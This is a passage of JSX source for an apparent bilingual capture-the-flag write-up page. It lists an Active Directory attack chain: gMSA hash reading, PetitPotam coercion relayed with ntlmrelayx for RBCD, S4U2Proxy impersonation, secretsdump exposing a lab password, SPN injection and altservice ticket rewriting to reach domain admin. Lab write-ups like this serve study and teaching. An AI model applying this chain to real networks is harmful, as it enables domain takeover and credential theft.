            <li><T fr={<><strong>gMSA</strong> : MS01$ membre de Domain Secure Servers → lecture des hashes gMSA_ADCS_prod$ et gMSA_ADFS_prod$</>} en={<><strong>gMSA</strong>: MS01$ is in Domain Secure Servers → reading the gMSA_ADCS_prod$ and gMSA_ADFS_prod$ hashes</>} /></li>
            <li><T fr={<><strong>WinRM DC01</strong> : gMSA_ADCS_prod$ est admin local → foothold + déploiement Ligolo-ng</>} en={<><strong>WinRM DC01</strong>: gMSA_ADCS_prod$ is local admin → foothold + Ligolo-ng deployment</>} /></li>
            <li><T fr={<><strong>Ligolo-ng</strong> : tunnel L3 transparent → 192.168.100.2 (WEB01) directement joignable</>} en={<><strong>Ligolo-ng</strong>: transparent L3 tunnel → 192.168.100.2 (WEB01) reachable directly</>} /></li>
            <li><T fr={<><strong>RBCD</strong> : PetitPotam coerce WEB01$ → ntlmrelayx relay vers LDAPS → MS01$ inscrit dans msDS-AllowedToActOnBehalfOfOtherIdentity de WEB01$</>} en={<><strong>RBCD</strong>: PetitPotam coerces WEB01$ → ntlmrelayx relays to LDAPS → MS01$ written into WEB01$&apos;s msDS-AllowedToActOnBehalfOfOtherIdentity</>} /></li>
            <li><T fr={<><strong>S4U2Proxy</strong> : MS01$ impersonate Administrator sur WEB01 (CIFS) → secretsdump → LSA DefaultPassword → a.white:E2nvAOKSz5Xz2MJu + user.txt</>} en={<><strong>S4U2Proxy</strong>: MS01$ impersonates Administrator on WEB01 (CIFS) → secretsdump → LSA DefaultPassword → a.white:E2nvAOKSz5Xz2MJu + user.txt</>} /></li>
            <li><T fr={<><strong>ForceChangePassword</strong> : a.white change le mot de passe de a.white_adm (délégation contrainte avec Protocol Transition sur HTTP/WEB01)</>} en={<><strong>ForceChangePassword</strong>: a.white changes a.white_adm&apos;s password (constrained delegation with Protocol Transition on HTTP/WEB01)</>} /></li>
            <li><T fr={<><strong>SPN Injection</strong> : HTTP/WEB01 déplacé de WEB01$ vers DC01$ (WriteSPN via groupe IT)</>} en={<><strong>SPN injection</strong>: HTTP/WEB01 moved from WEB01$ to DC01$ (WriteSPN through the IT group)</>} /></li>
            <li><T fr={<><strong>altservice</strong> : S4U2Proxy HTTP/WEB01 (chiffré avec clé DC01$) réécrit en CIFS/DC01 → ticket Administrator valide sur DC01</>} en={<><strong>altservice</strong>: S4U2Proxy for HTTP/WEB01 (encrypted with DC01$&apos;s key) rewritten as CIFS/DC01 → valid Administrator ticket on DC01</>} /></li>
            <li><T fr={<><strong>root.txt</strong> via nxc smb avec le ticket Kerberos</>} en={<><strong>root.txt</strong> through nxc smb with the Kerberos ticket</>} /></li>
          </ul>
        </section>

      </article>
      </SpoilerWrapper>
    </div>
  );
}
